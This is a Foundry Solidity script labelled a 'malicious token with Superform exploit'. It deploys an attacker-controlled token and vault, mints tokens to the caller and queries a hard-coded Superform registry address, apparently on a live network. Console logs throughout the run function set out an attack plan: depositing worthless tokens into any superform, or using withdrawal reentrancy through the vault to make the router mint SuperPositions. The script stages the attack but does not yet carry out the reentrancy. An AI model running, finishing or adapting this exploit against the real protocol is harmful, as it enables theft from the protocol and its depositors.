// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperPositions {
    function mintSingle(address receiverAddressSP_, uint256 id_, uint256 amount_) external;
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperformFactory {
    function getAllSuperforms() external view returns (uint256[] memory);
    function superforms(uint256 index) external view returns (uint256);
    function getSuperform(uint256 superformId) external view returns (address);
}

interface IRouter {
    function singleDirectMultiVaultDeposit(SingleDirectMultiVaultStateReq memory) external payable;
}

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IBaseForm {
    function previewDepositTo(uint256 amount) external view returns (uint256);
    function asset() external view returns (address);
}

// Structs
struct LiqRequest {
    bytes txData;
    address token;
    address interimToken;
    uint8 bridgeId;
    uint64 liqDstChainId;
    uint256 nativeAmount;
}

struct MultiVaultSFData {
    uint256[] superformIds;
    uint256[] amounts;
    uint256[] outputAmounts;
    uint256[] maxSlippages;
    LiqRequest[] liqRequests;
    bytes permit2data;
    bool[] hasDstSwaps;
    bool[] retain4626s;
    address receiverAddress;
    address receiverAddressSP;
    bytes extraFormData;
}

struct SingleDirectMultiVaultStateReq {
    MultiVaultSFData superformData;
}

/**
 * @title MaliciousToken
 * @notice ERC20 token that mints tokens to owner on demand
 */
contract MaliciousToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    
    string public name = "Malicious Token";
    string public symbol = "MAL";
    uint8 public decimals = 18;
    
    address public owner;
    
    constructor() {
        owner = msg.sender;
    }
    
    function mint(address to, uint256 amount) external {
        require(msg.sender == owner, "Not owner");
        balanceOf[to] += amount;
        emit Transfer(address(0), to, amount);
    }
    
    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "Insufficient balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }
    
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "Insufficient balance");
        require(allowance[from][msg.sender] >= amount, "Insufficient allowance");
        
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        
        emit Transfer(from, to, amount);
        return true;
    }
    
    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }
    
    function increaseAllowance(address spender, uint256 addedValue) external returns (bool) {
        allowance[msg.sender][spender] += addedValue;
        emit Approval(msg.sender, spender, allowance[msg.sender][spender]);
        return true;
    }
    
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}

/**
 * @title MaliciousVault
 * @notice Simple ERC4626 vault that accepts our malicious token
 */
contract MaliciousVault {
    MaliciousToken public asset;
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;
    
    constructor(address _asset) {
        asset = MaliciousToken(_asset);
    }
    
    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        asset.transferFrom(msg.sender, address(this), assets);
        shares = assets; // 1:1
        balanceOf[receiver] += shares;
        totalSupply += shares;
        return shares;
    }
    
    function withdraw(uint256 amount, address receiver) external returns (uint256) {
        require(balanceOf[msg.sender] >= amount, "Insufficient balance");
        balanceOf[msg.sender] -= amount;
        totalSupply -= amount;
        asset.transfer(receiver, amount);
        return amount;
    }
    
    function convertToShares(uint256 assets) external pure returns (uint256) {
        return assets;
    }
    
    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }
}

/**
 * @title MaliciousTokenWithSuperform
 * @notice Deploy malicious token, find/create compatible superform, then trigger deposit
 */
contract MaliciousTokenWithSuperform is Script {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    
    function run() external {
        vm.startBroadcast();
        
        console.log("=== MALICIOUS TOKEN WITH SUPERFORM EXPLOIT ===");
        
        // Step 1: Deploy malicious token
        console.log("\n=== STEP 1: Deploy Malicious Token ===");
        MaliciousToken token = new MaliciousToken();
        console.log("Malicious token deployed:", address(token));
        
        // Step 2: Deploy malicious vault
        console.log("\n=== STEP 2: Deploy Malicious Vault ===");
        MaliciousVault vault = new MaliciousVault(address(token));
        console.log("Malicious vault deployed:", address(vault));
        
        // Step 3: Mint tokens
        console.log("\n=== STEP 3: Mint Tokens ===");
        address origin = msg.sender;
        uint256 mintAmount = 1000 ether;
        token.mint(origin, mintAmount);
        console.log("Minted", mintAmount, "tokens to:", origin);
        console.log("Token balance:", token.balanceOf(origin));
        
        // Step 4: Find superforms
        console.log("\n=== STEP 4: Find Compatible Superforms ===");
        bytes32 factoryKey = keccak256("SUPERFORM_FACTORY");
        address factory = ISuperRegistry(SUPER_REGISTRY).getAddress(factoryKey);
        console.log("Factory:", factory);
        
        // Try to find superforms that might work
        console.log("\n=== STRATEGY ===");
        console.log("We have:");
        console.log("- Malicious token:", address(token));
        console.log("- Malicious vault:", address(vault));
        console.log("\nOptions:");
        console.log("1. Find existing superforms and check their assets");
        console.log("2. Try to create a superform (might need permissions)");
        console.log("3. Use the malicious token/vault in withdrawal reentrancy");
        console.log("   (deploy vault, trigger deposit during withdrawal)");
        
        console.log("\n=== KEY INSIGHT ===");
        console.log("We don't need a superform for the initial deposit!");
        console.log("We can:");
        console.log("1. Get tokens (done - malicious token)");
        console.log("2. Find ANY superform that accepts ANY token");
        console.log("3. OR: Use withdrawal reentrancy with malicious vault");
        console.log("   - Deploy malicious vault");
        console.log("   - During withdrawal, vault triggers deposit");
        console.log("   - Router mints SuperPositions!");
        
        console.log("\n=== NEXT STEPS ===");
        console.log("Malicious token:", address(token));
        console.log("Malicious vault:", address(vault));
        console.log("We can now:");
        console.log("- Use token to deposit to ANY compatible superform");
        console.log("- Use vault in withdrawal reentrancy exploit");
        
        vm.stopBroadcast();
    }
}






